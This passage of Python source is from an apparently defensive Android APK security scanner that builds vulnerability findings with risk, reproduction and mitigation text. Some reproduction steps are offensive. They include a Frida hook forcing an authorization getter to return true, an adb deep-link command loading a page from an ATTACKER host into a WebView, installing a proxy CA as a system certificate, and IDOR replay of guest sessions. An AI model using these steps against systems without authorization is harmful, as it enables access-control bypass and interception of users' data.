                if cls.startswith(_LIB_DOTTED):
                    continue
                found[_bk] = cls
        # hygiene presence flags (aggregated app-wide -> absence is the finding)
        if "_hyg_flagsecure" not in found and "FLAG_SECURE" in text:
            found["_hyg_flagsecure"] = "1"
        # match case-insensitively over `low`, whole test under the not-in-found
        # guard: the old `A and B or C` parsed as `(A and B) or C`, and B tested a
        # mixed-case literal against lowercased text so it could never match.
        if "_hyg_filtertouches" not in found and "filtertoucheswhenobscured" in low:
            found["_hyg_filtertouches"] = "1"
        if "_hyg_debuglog" not in found and ("Landroid/util/Log;->d(" in text
                                             or "Landroid/util/Log;->v(" in text):
            cm = _CLASS_RE.search(text)
            found["_hyg_debuglog"] = (cm.group(1)[1:-1].replace("/", ".") if cm else rel)
        if "_hyg_sendbroadcast" not in found and "->sendBroadcast(" in text:
            cm = _CLASS_RE.search(text)
            found["_hyg_sendbroadcast"] = (cm.group(1)[1:-1].replace("/", ".") if cm else rel)
        # custom TrustManager / HostnameVerifier behavioural check
        if _TM_IFACE in text or _HV_IFACE in text:
            cm = _CLASS_RE.search(text)
            cls = cm.group(1) if cm else rel
            if not cls.startswith(_LIB_PREFIXES):
                trust_all = False
                mm = _CHECK_SRV.search(text)
                if mm:
                    body = mm.group(0)
                    # trust-all if it never throws / never checks a certificate
                    trust_all = ("throw" not in body and
                                 "CertificateException" not in body and
                                 "checkValidity" not in body)
                custom_tms.append((cls, trust_all))
    return found, custom_tms, auth


def _scan_smali(unpacked, workers):
    files = []
    for sd in unpacked.smali_dirs:
        base = deepscan._op(sd)
        for dp, _dn, fs in os.walk(base):
            for fn in fs:
                if fn.endswith(".smali"):
                    ap = os.path.join(dp, fn)
                    files.append((ap, os.path.relpath(ap, base).replace("\\", "/")))
    if not files:
        return {}, [], {}
    chunk = max(200, len(files) // (workers * 8) or 1)
    batches = [files[i:i + chunk] for i in range(0, len(files), chunk)]
    merged, custom, auth = {}, [], {}
    used = False
    if workers > 1 and len(files) > 1000:
        try:
            from concurrent.futures import ProcessPoolExecutor
            with ProcessPoolExecutor(max_workers=workers) as ex:
                for f, tms, au in ex.map(_smali_worker, batches):
                    for k, v in f.items():
                        merged.setdefault(k, v)
                    custom.extend(tms)
                    for k, v in au.items():
                        auth.setdefault(k, v)
            used = True
        except Exception:
            used = False
    if not used:
        for b in batches:
            f, tms, au = _smali_worker(b)
            for k, v in f.items():
                merged.setdefault(k, v)
            custom.extend(tms)
            for k, v in au.items():
                auth.setdefault(k, v)
    return merged, custom, auth


# ---------------------------------------------------------------------------
#  auth-surface: guest/anonymous access + client-side flags (broken access ctrl)
# ---------------------------------------------------------------------------
_GUEST_RES_RE = re.compile(
    r'"[^"]*(?:continue as guest|access as guest|browse as guest|as a guest|'
    r'skip (?:login|sign|for now)|continue without (?:login|signing)|'
    r'guest (?:mode|access|login))[^"]*"', re.I)


def _scan_auth_resources(unpacked):
    """Look in decoded string resources for UI evidence of guest/skip-login access."""
    ev = []
    if not unpacked.res_dir:
        return ev
    vroot = unpacked.res_dir
    for dp, _dn, fs in os.walk(deepscan._op(vroot)):
        for fn in fs:
            if not (fn.endswith(".xml") and "values" in dp.lower()):
                continue
            try:
                with open(os.path.join(dp, fn), "rb") as f:
                    t = f.read(2_000_000).decode("utf-8", "replace")
            except OSError:
                continue
            for m in _GUEST_RES_RE.finditer(t):
                s = m.group(0).strip('"')
                if s not in ev:
                    ev.append(s)
                if len(ev) >= 6:
                    return ev
    return ev


def _build_auth_findings(auth, res_evidence):
    F = []
    guest = auth.get("guest-access") or auth.get("anon-access")
    if guest or res_evidence:
        tok, cls = (guest if guest else ("guest UI", None))
        ev_bits = []
        if guest:
            ev_bits.append("code: %s (%s)" % (guest[0], guest[1]))
        if res_evidence:
            ev_bits.append("UI: " + "; ".join(res_evidence[:3]))
        F.append({
            "id": "auth-guest-access",
            "title": "Guest / unauthenticated access path",
            "severity": "high", "category": "auth",
            "location": (guest[1] if guest else "res/values/strings.xml"),
            "evidence": " | ".join(ev_bits),
            "description": "The app exposes a guest / anonymous / skip-login access path. Such "
                           "sessions are frequently under-authorized on the server: they reach "
                           "screens and API calls meant for authenticated users.",
            "risk": "If the backend does not fully enforce authorization for guest/anonymous "
                    "sessions, a guest can reach authenticated functionality and — by changing "
                    "resource identifiers — read or modify OTHER users' data (broken access "
                    "control / IDOR). This is a common critical-severity finding.",
            "reproduce": [
                "Launch the app and take the guest / \"continue as guest\" / skip-login path.",
                "Proxy the device through Burp/mitmproxy and record the guest session token/cookie.",
                "Replay requests to authenticated endpoints (see the API surface list) using the "
                "guest session — check which succeed.",
                "For endpoints that carry a user/account id, change it to another value and see if "
                "you receive another user's data (IDOR).",
            ],
            "mitigation": "Enforce server-side authorization on EVERY endpoint; scope guest sessions "
                          "to a strict allowlist of non-sensitive operations; never rely on the client "
                          "to hide privileged screens/calls.",
            "masvs": "MASVS-AUTH-1"})
    flags = auth.get("clientside-auth")
    if flags:
        tok, cls = flags
        F.append({
            "id": "auth-clientside-flag",
            "title": "Client-side authorization / entitlement flag",
            "severity": "medium", "category": "auth",
            "location": cls, "evidence": "%s (%s)" % (tok, cls),
            "description": "The app branches on a locally-held authorization/entitlement flag "
                           "(e.g. %s). If the decision is made on-device, it can be flipped." % tok,
            "risk": "If premium/admin/role state is decided client-side rather than enforced by the "
                    "server, hooking the getter (Frida) or editing local state unlocks paid/privileged "
                    "features and may expose privileged API calls.",
            "reproduce": [
                "Frida-hook the flag's getter to always return true: "
                "`Java.use('<class>').<method>.implementation = function(){ return true; }`.",
                "Observe whether premium/admin UI and its API calls become available.",
                "Confirm server-side: does the backend independently reject the privileged call?",
            ],
            "mitigation": "Make entitlements server-authoritative; treat client flags as UI hints only "
                          "and re-check every privileged action on the backend.",
            "masvs": "MASVS-AUTH-2"})
    return F


# ---------------------------------------------------------------------------
#  JavaScript tamper protection (scans the JS bundle, not smali)
# ---------------------------------------------------------------------------
_JS_TAMPER = [
    ("js-tamper-protection", [b"jscrambler", b"_jscramblerPolyfill", b"jscramblerTamper"]),
    ("codepush-signing", [b"CodePushPublicKey", b"codePushPublicKey"]),
]


def _scan_js_tamper(unpacked):
    """Scan React-Native / Cordova JS bundles for self-defending / integrity
    markers (Jscrambler, CodePush code-signing). Returns {mechanism_id: evidence}."""
    hits = {}
    base = unpacked.raw_dir
    for dp, _dn, fs in os.walk(deepscan._op(base)):
        for fn in fs:
            low = fn.lower()
            if not (low.endswith((".bundle", ".jsbundle", ".js", ".hbc")) or "bundle" in low):
                continue
            try:
                with open(os.path.join(dp, fn), "rb") as f:
                    b = f.read(64 * 1024 * 1024)
            except OSError:
                continue
            for mid, toks in _JS_TAMPER:
                if mid in hits:
                    continue
                for t in toks:
                    if t in b:
                        hits[mid] = t.decode("ascii", "replace")
                        break
    return hits


# ---------------------------------------------------------------------------
#  native + manifest + framework
# ---------------------------------------------------------------------------
def _scan_native(unpacked):
    hits, so_names, so_paths = {}, [], []
    base = unpacked.raw_dir
    for dp, _dn, fs in os.walk(deepscan._op(base)):
        for fn in fs:
            if not fn.endswith(".so"):
                continue
            so_names.append(fn)
            ap = os.path.join(dp, fn)
            so_paths.append(ap)
            try:
                with open(ap, "rb") as f:
                    # Flutter/Unity/Xamarin pack all app logic into one large .so
                    # (libapp.so / libil2cpp.so can be tens of MB); read enough that
                    # pinning / anti-debug strings late in the blob aren't truncated.
                    b = f.read(96 * 1024 * 1024)
            except OSError:
                continue
            for sig in _NATIVE_SIGNALS:
                sid, subs = sig[0], sig[7]
                if sid in hits:
                    continue
                for s in subs:
                    if s in b:
                        hits[sid] = s.decode("ascii", "replace")
                        break

    # also match native signals over Ghidra-decompiled C (when present): the
    # function/symbol names survive as text, sharpening native SSL/root detection.
    nsrc = getattr(unpacked, "native_src_dir", None)
    if nsrc and os.path.isdir(deepscan._op(nsrc)):
        for dp, _dn, fs in os.walk(deepscan._op(nsrc)):
            for fn in fs:
                if not fn.endswith((".c", ".txt")):
                    continue
                try:
                    with open(os.path.join(dp, fn), "rb") as f:
                        b = f.read(48 * 1024 * 1024)
                except OSError:
                    continue
                for sig in _NATIVE_SIGNALS:
                    sid, subs = sig[0], sig[7]
                    if sid in hits:
                        continue
                    for s in subs:
                        if s in b:
                            hits[sid] = s.decode("ascii", "replace")
                            break

    # lightweight symbol/import pass via objdump or rizin (no Ghidra/JVM needed):
    # matches native signals against the dynamic symbol + import table, which is
    # cleaner and more precise than a raw-byte grep over a huge stripped blob
    # (e.g. an imported `ptrace` / `fork` / pinning symbol that isn't a literal
    # string elsewhere). Bounded: one binary per basename, arm64 preferred.
    _native_symbol_scan(so_paths, hits, getattr(unpacked, "tool_log", None))
    return hits, so_names


def _native_symbol_scan(so_paths, hits, log, cap=8, per_file_timeout=90):
    """Run objdump/rizin symbol dumps on a bounded set of .so and fold any extra
    _NATIVE_SIGNALS matches into `hits` (in place). No-op when neither tool exists."""
    from . import tools as _T
    if not _T.get_tools().have_native_symbols:
        return
    # dedupe by basename, prefer the arm64-v8a build of each lib
    chosen = {}
    for p in so_paths:
        bn = os.path.basename(p)
        if bn not in chosen or "arm64" in p.replace("\\", "/").lower():
            chosen[bn] = p
    for p in list(chosen.values())[:cap]:
        try:
            text = _T.native_symbols(p, timeout=per_file_timeout, log=log)
        except Exception:
            continue
        if not text:
            continue
        b = text.encode("utf-8", "replace")
        for sig in _NATIVE_SIGNALS:
            sid, subs = sig[0], sig[7]
            if sid in hits:
                continue
            for s in subs:
                if s in b:
                    hits[sid] = s.decode("ascii", "replace")
                    break


def _detect_frameworks(so_names, unpacked):
    names = set(so_names)
    fws = []
    for fid, fname, lib, note, guides in _FRAMEWORK_LIBS:
        if lib in names:
            fws.append({"id": fid, "name": fname, "note": note, "guides": guides})

    # Hybrid web frameworks (Cordova / Capacitor / Ionic) ship no distinctive .so —
    # the app is HTML/JS running in a WebView under assets/. Detect by marker files.
    cordova = capacitor = ionic = False
    base = deepscan._op(unpacked.raw_dir)
    for dp, _dn, fs in os.walk(base):
        dl = dp.replace("\\", "/").lower()
        under_web = ("/assets/www" in dl or "/assets/public" in dl or dl.endswith("/assets"))
        if dl.endswith("/assets/public"):
            capacitor = True
        for fn in fs:
            low = fn.lower()
            if low in ("cordova.js", "cordova_plugins.js"):
                cordova = True
            elif low in ("capacitor.config.json", "capacitor.plugins.json"):
                capacitor = True
            elif low == "config.xml" and under_web:
                cordova = True
            if under_web and (low.startswith("ionic") or low == "ionic.config.json"):
                ionic = True
    if capacitor:
        fws.append({"id": "capacitor", "name": "Capacitor (hybrid WebView)",
                    "note": "App UI/logic is HTML/JS in a WebView (assets/public). Inspect the bundled "
                            "JS for secrets, endpoints and auth logic; SSL pinning (if any) is usually a "
                            "Capacitor/Cordova plugin, so a system-CA + proxy or frida-ssl-universal often "
                            "suffices. Also audit the native bridge (@CapacitorPlugin) for exposed methods.",
                    "guides": ["frida-ssl-universal"]})
    elif cordova:
        fws.append({"id": "cordova", "name": "Apache Cordova / PhoneGap (hybrid WebView)",
                    "note": "App UI/logic is HTML/JS in a WebView (assets/www). Inspect the bundled JS for "
                            "secrets, endpoints and auth logic; SSL pinning (if any) is usually a Cordova "
                            "plugin (cordova-plugin-advanced-http), so a system-CA + proxy or "
                            "frida-ssl-universal often suffices. Audit exposed plugins / the JS bridge.",
                    "guides": ["frida-ssl-universal"]})
    if ionic:
        fws.append({"id": "ionic", "name": "Ionic (hybrid WebView UI)",
                    "note": "Ionic UI layer riding on Cordova/Capacitor — same WebView/JS attack surface.",
                    "guides": []})
    return fws


# For cross-platform frameworks the app's real source language is the framework's,
# not the thin Java/Kotlin host shim — map it so we report Dart/C#/JS, not Kotlin.
_FRAMEWORK_LANG = {
    "flutter": "Dart (Flutter)",
    "react-native": "JavaScript / TypeScript (React Native)",
    "xamarin": "C# / .NET (Xamarin / MAUI)",
    "unity": "C# (Unity / IL2CPP)",
    "capacitor": "JavaScript / HTML (Capacitor hybrid)",
    "cordova": "JavaScript / HTML (Cordova hybrid)",
    "ionic": "JavaScript / HTML (Ionic hybrid)",
}


def _detect_language(unpacked, so_names, frameworks, package=None):
    """Report the app's primary source language / build.

    For a cross-platform framework the language is the framework's (Dart/C#/JS).
    For a native Android app we distinguish Kotlin vs Java by the @kotlin.Metadata
    annotation the Kotlin compiler stamps on every Kotlin class — measured over the
    app's OWN package classes (not bundled libraries, most of which are Kotlin now)."""
    # Cross-platform build wins — its host Java/Kotlin shim is not the app's language.
    if frameworks:
        fid = frameworks[0].get("id")
        return {"primary": _FRAMEWORK_LANG.get(fid, frameworks[0].get("name", "cross-platform")),
                "kind": "framework", "framework": fid, "kotlin_pct": None,
                "detail": "cross-platform framework - native Android host is a thin shim"}

    base = deepscan._op(unpacked.raw_dir)
    pkg_path = ("/" + package.replace(".", "/") + "/") if package else None
    total = kot = 0
    kotlin_module = kotlin_runtime = False
    for dp, _dn, fs in os.walk(base):
        norm = dp.replace("\\", "/").lower()
        for fn in fs:
            low = fn.lower()
            if low.endswith(".kotlin_module"):
                kotlin_module = True
                continue
            if not low.endswith(".smali"):
                continue
            if ("/kotlin/" in norm or "/kotlinx/" in norm
                    or norm.endswith("/kotlin") or norm.endswith("/kotlinx")):
                kotlin_runtime = True
            # scope the ratio to the app's own package when we know it
            if pkg_path and pkg_path not in (norm + "/"):
                continue
            total += 1
            try:
                with open(os.path.join(dp, fn), "rb") as f:
                    head = f.read(1600)
            except OSError:
                continue
            if b"Lkotlin/Metadata;" in head:
                kot += 1

    pct = (100.0 * kot / total) if total else None
    if total >= 30 and pct is not None:
        if pct >= 65:
            primary = "Kotlin"
        elif pct <= 10:
            primary = "Java"
        else:
            primary = "Java / Kotlin (mixed)"
        detail = "%d%% of %d app classes carry Kotlin metadata" % (round(pct), total)
    else:
        # too few app-owned classes to sample (heavily minified / relocated): fall
        # back to presence of the Kotlin runtime / module metadata.
        if kotlin_module or kotlin_runtime:
            primary = "Kotlin / mixed"
            detail = "Kotlin runtime bundled; app classes minified/relocated so the ratio couldn't be sampled"
        else:
            primary = "Java"
            detail = "no Kotlin markers found"
    return {"primary": primary, "kind": "native", "framework": None,
            "kotlin_pct": round(pct) if pct is not None else None,
            "kotlin_classes": kot, "app_classes": total,
            "kotlin_runtime": kotlin_runtime, "kotlin_module": kotlin_module,
            "detail": detail}


def _scan_nsc(unpacked):
    """Decoded network_security_config: look for <pin-set> and cleartext flags."""
    has_pin, cleartext, snippet = False, None, None
    if not unpacked.res_dir:
        return has_pin, cleartext, snippet
    xmldir = os.path.join(unpacked.res_dir, "xml")
    if not os.path.isdir(xmldir):
        return has_pin, cleartext, snippet
    for fn in os.listdir(deepscan._op(xmldir)):
        if not fn.endswith(".xml"):
            continue
        try:
            with open(deepscan._op(os.path.join(xmldir, fn)), "rb") as f:
                t = f.read(400_000).decode("utf-8", "replace")
        except OSError:
            continue
        if "<pin-set" in t or "<pin " in t:
            has_pin = True
            i = t.find("<pin-set")
            snippet = t[max(0, i - 40):i + 400]
        if 'cleartextTrafficPermitted="true"' in t:
            cleartext = True
    return has_pin, cleartext, snippet


def _nsc_trust_findings(unpacked):
    """Network Security Config trust-anchor weaknesses: trusting user-installed
    CAs (MITM-friendly) and shipping debug-overrides to production."""
    F = []
    if not unpacked.res_dir:
        return F
    xmldir = os.path.join(unpacked.res_dir, "xml")
    if not os.path.isdir(deepscan._op(xmldir)):
        return F
    user_trust = debug_over = False
    custom_cas = []
    for fn in os.listdir(deepscan._op(xmldir)):
        if not fn.endswith(".xml"):
            continue
        try:
            with open(deepscan._op(os.path.join(xmldir, fn)), "rb") as f:
                t = f.read(400_000).decode("utf-8", "replace")
        except OSError:
            continue
        low = t.lower()
        if "<certificates" in low and 'src="user"' in low.replace(" ", ""):
            user_trust = True
        if "<debug-overrides" in low:
            debug_over = True
        # custom bundled CA trust anchor: src that is neither "system" nor "user"
        # (e.g. src="@raw/mobily_otel_certificate") — a private CA shipped in the app
        for cm in re.finditer(r'<certificates[^>]*\bsrc\s*=\s*"([^"]+)"', t, re.I):
            src = cm.group(1).strip()
            if src.lower() not in ("system", "user") and src not in custom_cas:
                custom_cas.append(src)
    if user_trust:
        F.append({
            "id": "nsc-user-ca", "title": "Network Security Config trusts user-installed CAs",
            "severity": "medium", "category": "config",
            "location": "res/xml network security config -> <certificates src=\"user\">",
            "evidence": "trust-anchors include src=\"user\"",
            "description": "The app's Network Security Config trusts certificates added to the USER store, not "
                           "just the system store.",
            "risk": "Any user-installed CA (including a pentester's or malware's) is trusted, so TLS can be "
                    "intercepted with just a proxy CA — this also defeats the Android 7+ default that ignores "
                    "user CAs. On a sensitive app this is effectively opt-in MITM.",
            "reproduce": ["Install a proxy CA in the user store and route traffic through Burp — it decrypts without root."],
            "mitigation": "Trust only the system store (remove src=\"user\"); pin certificates for sensitive domains.",
            "masvs": "MASVS-NETWORK-1"})
    if debug_over:
        F.append({
            "id": "nsc-debug-overrides", "title": "Network Security Config ships <debug-overrides>",
            "severity": "low", "category": "config",
            "location": "res/xml network security config -> <debug-overrides>",
            "evidence": "<debug-overrides> present",
            "description": "A <debug-overrides> block is present in the shipped config.",
            "risk": "debug-overrides apply only when android:debuggable is true, but their presence often means "
                    "relaxed trust (extra CAs) was intended for testing — verify the release build isn't debuggable "
                    "and that these anchors can't be reached.",
            "reproduce": ["Confirm the release APK is not debuggable; review the debug-overrides trust anchors."],
            "mitigation": "Remove debug-overrides from release configs; never ship test trust anchors.",
            "masvs": "MASVS-NETWORK-2"})
    for src in custom_cas:
        info = _read_bundled_cert(unpacked, src)
        who = info["subject"] if info else src
        base = src.split("/")[-1]
        cert_file = info["file"] if info else ("res/raw/%s.*" % base)

        plain = ("In plain words: besides the normal certificate authorities (CAs) that ship with "
                 "Android, this app has been told to ALSO trust a certificate that is packed inside the "
                 "APK itself (the file %s). Any HTTPS server whose certificate was issued by this "
                 "private authority is trusted by the app, for the domains listed in its network "
                 "security config. This is the app owner's own \"root of trust.\"" % cert_file)
        if info:
            plain += "\n\n" + _format_cert(info)

        F.append({
            "id": "nsc-custom-ca",
            "title": "The app bundles and trusts its own private certificate authority (CA)",
            "severity": "low", "category": "config",
            "location": cert_file,
            "evidence": ("Trusted bundled CA: %s" % who) + (" (expires %s)" % info["expires"] if info else ""),
            "description": plain,
            "risk": "Why it matters, in plain words: trusting a certificate baked into the app is weaker "
                    "than true certificate pinning. Anyone who gets hold of this CA's private key can "
                    "create fake certificates that the app will accept. It also tells you the app talks "
                    "to private/internal servers (often a company's own infrastructure or an inspection "
                    "proxy), which is useful reconnaissance.",
            "reproduce": [
                "See every detail of the trusted certificate:  `openssl x509 -in %s -noout -text`"
                "   — prints the full certificate (who issued it, validity, key, extensions)." % cert_file,
                "To READ this app's HTTPS traffic you make your proxy's CA trusted by the app. Which "
                "method you need depends on how the app trusts certificates:",
                "  • If the app trusts user-installed CAs: just install your Burp/mitmproxy CA via "
                "Settings → Security → Install a certificate   — simplest case, no root needed.",
                "  • If the app trusts only the SYSTEM store (the Android 7+ default — and this app's case): "
                "install your proxy CA as a system cert on a rooted device/emulator: compute its name with "
                "`openssl x509 -inform PEM -subject_hash_old -in burp.pem -noout` then push it to "
                "`/system/etc/security/cacerts/<hash>.0` (chmod 644)   — this is exactly what we did to "
                "intercept this app.",
                "  • If the app PINS certificates (not the case here): a trusted CA is not enough — you must "
                "bypass pinning with Frida / objection   — only needed when pinning is present.",
                "Check which <domain> entries this trust-anchor covers in res/xml/network_security_config.xml"
                "   — tells you which traffic actually uses the bundled CA.",
            ],
            "mitigation": "Prefer real public-key pinning (a <pin-set> in the network security config) over "
                          "trusting a whole bundled CA; limit the trust-anchor to only the domains that need "
                          "it; and keep the CA's private key secret.",
            "masvs": "MASVS-NETWORK-2",
            "cert": info,
        })
    return F


def _format_cert(c):
    """Human-readable full certificate dump for a finding description."""
    lines = ["Full certificate (decoded):",
             "  Subject (who it is for):  %s" % c.get("subject", "?"),
             "  Issuer  (who signed it):  %s" % c.get("issuer", "?"),
             "  Self-signed (a root CA):  %s" % ("yes" if c.get("self_signed") else "no"),
             "  Is a certificate authority: %s" % ("yes" if c.get("is_ca") else "no"),
             "  Valid from:  %s" % c.get("valid_from", "?"),
             "  Valid until: %s" % c.get("expires", "?"),
             "  Public key:  %s %s" % (c.get("key_type", "?"),
                                       ("%d-bit" % c["key_bits"]) if c.get("key_bits") else ""),
             "  Signature:   %s" % c.get("sig_algo", "?"),
             "  Serial:      %s" % c.get("serial", "?")]
    if c.get("sans"):
        lines.append("  Covers (SAN): %s" % ", ".join(c["sans"]))
    lines.append("  SHA-256 fingerprint: %s" % c.get("sha256", "?"))
    lines.append("  SHA-1 fingerprint:   %s" % c.get("sha1", "?"))
    return "\n".join(lines)


def _read_bundled_cert(unpacked, src):
    """Resolve a @raw/<name> (or similar) NSC trust-anchor to the bundled cert file
    and FULLY decode it. Returns None if it can't be parsed (e.g. a .bks keystore),
    in which case the finding is still reported without cert detail."""
    if not getattr(unpacked, "res_dir", None):
        return None
    name = src.split("/")[-1].split(".")[0]
    rawdir = os.path.join(unpacked.res_dir, "raw")
    try:
        files = os.listdir(deepscan._op(rawdir))
    except OSError:
        return None
    match = next((fn for fn in files if fn.split(".")[0] == name), None)
    if not match:
        return None
    try:
        with open(deepscan._op(os.path.join(rawdir, match)), "rb") as f:
            data = f.read(500_000)
        from cryptography import x509
        from cryptography.hazmat.primitives import hashes, serialization
        try:
            cert = x509.load_der_x509_certificate(data)
        except Exception:
            cert = x509.load_pem_x509_certificate(data)

        def _hexfp(alg):
            return ":".join("%02X" % b for b in cert.fingerprint(alg))

        nb = getattr(cert, "not_valid_before_utc", None) or cert.not_valid_before
        na = getattr(cert, "not_valid_after_utc", None) or cert.not_valid_after
        pk = cert.public_key()
        sans = []
        try:
            ext = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName)
            sans = [str(n.value) for n in ext.value]
        except Exception:
            pass
        is_ca = False
        try:
            is_ca = bool(cert.extensions.get_extension_for_class(x509.BasicConstraints).value.ca)
        except Exception:
            pass
        try:
            pem = cert.public_bytes(serialization.Encoding.PEM).decode("ascii", "replace")
        except Exception:
            pem = ""
        return {
            "file": "res/raw/" + match,
            "subject": cert.subject.rfc4514_string(),
            "issuer": cert.issuer.rfc4514_string(),
            "self_signed": cert.subject == cert.issuer,
            "valid_from": nb.date().isoformat(),
            "expires": na.date().isoformat(),
            "serial": "%X" % cert.serial_number,
            "sig_algo": getattr(cert.signature_algorithm_oid, "_name", str(cert.signature_algorithm_oid)),
            "key_type": type(pk).__name__.replace("PublicKey", "").replace("_", ""),
            "key_bits": getattr(pk, "key_size", None),
            "is_ca": is_ca, "sans": sans[:20],
            "sha256": _hexfp(hashes.SHA256()), "sha1": _hexfp(hashes.SHA1()),
            "pem": pem,
        }
    except Exception:
        return None


# ---------------------------------------------------------------------------
#  obfuscation score
# ---------------------------------------------------------------------------
def _obfuscation(unpacked, sample=4000):
    short = total = 0
    for sd in unpacked.smali_dirs:
        base = deepscan._op(sd)
        for dp, _dn, fs in os.walk(base):
            for fn in fs:
                if not fn.endswith(".smali"):
                    continue
                total += 1
                stem = fn[:-6]
                if len(stem) <= 2 and stem.isalnum():
                    short += 1
                if total >= sample:
                    break
            if total >= sample:
                break
        if total >= sample:
            break
    if total == 0:
        return None
    ratio = short / total
    level = ("heavy" if ratio > 0.5 else "moderate" if ratio > 0.15 else "light")
    return {"ratio": round(ratio, 2), "level": level, "sampled": total}


# ---------------------------------------------------------------------------
#  entry point
# ---------------------------------------------------------------------------
def _build_behavior_findings(beh):
    """Rich located findings from behavioural signals (beh: id -> app class)."""
    F = []
    order = {"high": 0, "medium": 1, "low": 2, "info": 3}
    for sid, cls in beh.items():
        sig = _BEH_BY_ID.get(sid)
        if not sig:
            continue
        api = sig["tokens"][0].split("->")[-1].rstrip("(").lstrip("L") or sig["tokens"][0]
        F.append({
            "id": sig["id"], "title": sig["title"],
            "severity": sig["severity"], "category": sig["category"],
            "location": cls, "evidence": "%s uses %s" % (cls, api),
            "description": sig["desc"], "risk": sig["risk"],
            "reproduce": sig["repro"], "mitigation": sig["mit"],
            "masvs": sig["masvs"],
            **({"cwe": sig["cwe"]} if sig.get("cwe") else {}),
        })
    F.sort(key=lambda f: order.get(f["severity"], 9))
    return F


def _build_code_findings(webview_taint, pi_mutable, target_sdk):
    F = []
    if webview_taint:
        F.append({
            "id": "webview-deeplink-taint",
            "title": "Deep-link input reaches a WebView (possible XSS / RCE)",
            "severity": "high", "category": "webview", "location": webview_taint,
            "evidence": webview_taint + " reads intent input AND calls WebView.loadUrl/loadData",
            "description": "A class consumes attacker-influenceable intent data (extras / URI / "
                           "query params) and drives a WebView with it.",
            "risk": "If the URL/HTML is attacker-controlled, a crafted deep link can load arbitrary "
                    "web content in the app's WebView — phishing/XSS, and full RCE if a JavaScript "
                    "bridge (addJavascriptInterface) is exposed to that content.",
            "reproduce": [
                "Find the exported activity + scheme in the deep-link surface list.",
                "`adb shell am start -a android.intent.action.VIEW -d \"<scheme>://host/"
                "?url=https://ATTACKER/poc.html\" <pkg>`.",
                "Serve a poc.html that runs JS / calls any exposed bridge; observe it execute in-app.",
            ],
            "mitigation": "Never load intent-supplied URLs/HTML directly; allowlist origins, disable "
                          "JavaScript for untrusted content, and remove/restrict addJavascriptInterface.",
            "masvs": "MASVS-PLATFORM-2"})
    if pi_mutable:
        # target_sdk arrives from androguard as a string (e.g. "33") — coerce
        try:
            ts = int(target_sdk)
        except (TypeError, ValueError):
            ts = 0
        sev = "medium" if ts >= 31 else "low"
        F.append({
            "id": "pendingintent-mutable",
            "title": "Mutable PendingIntent",
            "severity": sev, "category": "config", "location": pi_mutable,
            "evidence": pi_mutable + " uses PendingIntent without FLAG_IMMUTABLE",
            "description": "A PendingIntent is created without FLAG_IMMUTABLE, so its base Intent can "
                           "be filled in by whoever receives it.",
            "risk": "A malicious app that obtains the PendingIntent can populate unfilled fields "
                    "(component/data/extras) and have your app perform the action with your app's "
                    "identity/permissions (intent hijacking / privilege escalation).",
            "reproduce": ["Locate the PendingIntent.getActivity/Broadcast/Service call in %s." % pi_mutable,
                          "Check whether a component is set and FLAG_IMMUTABLE is absent."],
            "mitigation": "Set FLAG_IMMUTABLE (required behaviour on Android 12+/targetSdk 31), and "
                          "always set an explicit component on the base Intent.",
            "masvs": "MASVS-PLATFORM-1"})
    return F


_KBCACHE_RE = re.compile(
    r'android:inputType="[^"]*(?:textPassword|textVisiblePassword|numberPassword|'
    r'textWebPassword)[^"]*"')


def _scan_keyboard_cache(unpacked):
    """Password fields in layouts that don't disable suggestions/personalized
    learning get cached by the keyboard (recoverable plaintext)."""
    if not unpacked.res_dir:
        return []
    hits = []
    for dp, _dn, fs in os.walk(deepscan._op(unpacked.res_dir)):
        if "layout" not in dp.lower():
            continue
        for fn in fs:
            if not fn.endswith(".xml"):
                continue
            try:
                with open(os.path.join(dp, fn), "rb") as f:
                    t = f.read(600_000).decode("utf-8", "replace")
            except OSError:
                continue
            for m in _KBCACHE_RE.finditer(t):
                seg = m.group(0)
                if "textNoSuggestions" not in seg and "textNoPersonalizedLearning" not in seg:
                    hits.append("res/layout/%s" % fn)
                    break
    return sorted(set(hits))[:12]


def _build_hygiene_findings(hyg, kbcache):
    """Low-severity hygiene checks (parity with common APK scanners)."""
    F = []
    # FLAG_SECURE / tapjacking — absence across the whole app
    if "flagsecure" not in hyg:
        F.append({
            "id": "no-flag-secure", "title": "No FLAG_SECURE (screens capturable / overlayable)",
            "severity": "low", "category": "platform", "location": "app code",
            "evidence": "WindowManager.LayoutParams.FLAG_SECURE never set",
            "description": "The app never sets FLAG_SECURE on any window, so its screens can be "
                           "screenshotted, screen-recorded, and shown in the recents thumbnail.",
            "risk": "Sensitive screens (login, OTP, payment, tokens) can be captured by malware with "
                    "screen-recording, by the OS recents snapshot, or overlaid by a tapjacking app.",
            "reproduce": ["Open a sensitive screen and take a screenshot / screen recording — it succeeds.",
                          "Check the recents (overview) thumbnail for exposed data."],
            "mitigation": "Add `getWindow().setFlags(FLAG_SECURE, FLAG_SECURE)` on activities that show "
                          "sensitive data.", "masvs": "MASVS-PLATFORM-3"})
    if "filtertouches" not in hyg:
        F.append({
            "id": "tapjacking", "title": "Tapjacking possible (no obscured-touch filtering)",
            "severity": "low", "category": "platform", "location": "app code",
            "evidence": "setFilterTouchesWhenObscured / filterTouchesWhenObscured not used",
            "description": "No view enables filterTouchesWhenObscured, so a malicious overlay can sit on "
                           "top and trick the user into tapping through it (tapjacking).",
            "risk": "An overlay app can hijack taps on sensitive buttons (grant permission, confirm "
                    "payment) without the user realising.",
            "reproduce": ["Draw a SYSTEM_ALERT_WINDOW overlay over a sensitive button and confirm taps "
                          "pass through."],
            "mitigation": "Set android:filterTouchesWhenObscured=\"true\" (or FLAG_SECURE) on sensitive "
                          "views/activities.", "masvs": "MASVS-PLATFORM-3"})
    if "debuglog" in hyg:
        F.append({
            "id": "debug-logging", "title": "Debug logging present in release",
            "severity": "info", "category": "code", "location": hyg["debuglog"],
            "evidence": "Log.d()/Log.v() calls present",
            "description": "The shipped app calls Log.d()/Log.v(). Debug logging often leaks tokens, "
                           "PII or request/response bodies to logcat.",
            "risk": "Any app with READ_LOGS (or a rooted/compromised device, or `adb logcat`) can read "
                    "whatever is logged.",
            "reproduce": ["`adb logcat | grep %s` while exercising the app; watch for sensitive data."
                          % (hyg["debuglog"].split(".")[-1])],
            "mitigation": "Strip logging in release (ProGuard `assumenosideeffects` on android.util.Log) "
                          "and never log secrets/PII.", "masvs": "MASVS-STORAGE-2"})
    if "sendbroadcast" in hyg:
        F.append({
            "id": "broadcast-unprotected", "title": "Broadcasts sent (review for missing permission)",
            "severity": "info", "category": "platform", "location": hyg["sendbroadcast"],
